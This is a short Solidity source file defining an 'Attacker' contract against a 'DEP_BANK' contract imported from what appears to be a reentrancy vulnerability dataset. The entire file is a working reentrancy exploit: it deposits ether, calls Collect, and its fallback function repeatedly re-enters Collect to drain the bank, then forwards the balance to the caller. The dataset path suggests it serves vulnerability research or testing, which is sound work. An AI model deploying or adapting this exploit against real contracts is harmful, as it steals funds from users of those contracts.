pragma solidity ^0.4.24;

import "../dataset/reentrancy/0xaae1f51cf3339f18b6d3f3bdc75a5facd744b0b8.sol";

contract Attacker {
    DEP_BANK public bank;
    uint public amount;

    constructor(address _bank) public {
        bank = DEP_BANK(_bank);
    }

    function attack() public payable {
        amount = msg.value;
        bank.Deposit.value(msg.value)();
        bank.Collect(amount);
    }

    function collect() public {
        msg.sender.transfer(address(this).balance);
    }

    function() public payable {
        if (address(bank).balance >= amount) {
            bank.Collect(amount);
        }
    }
}
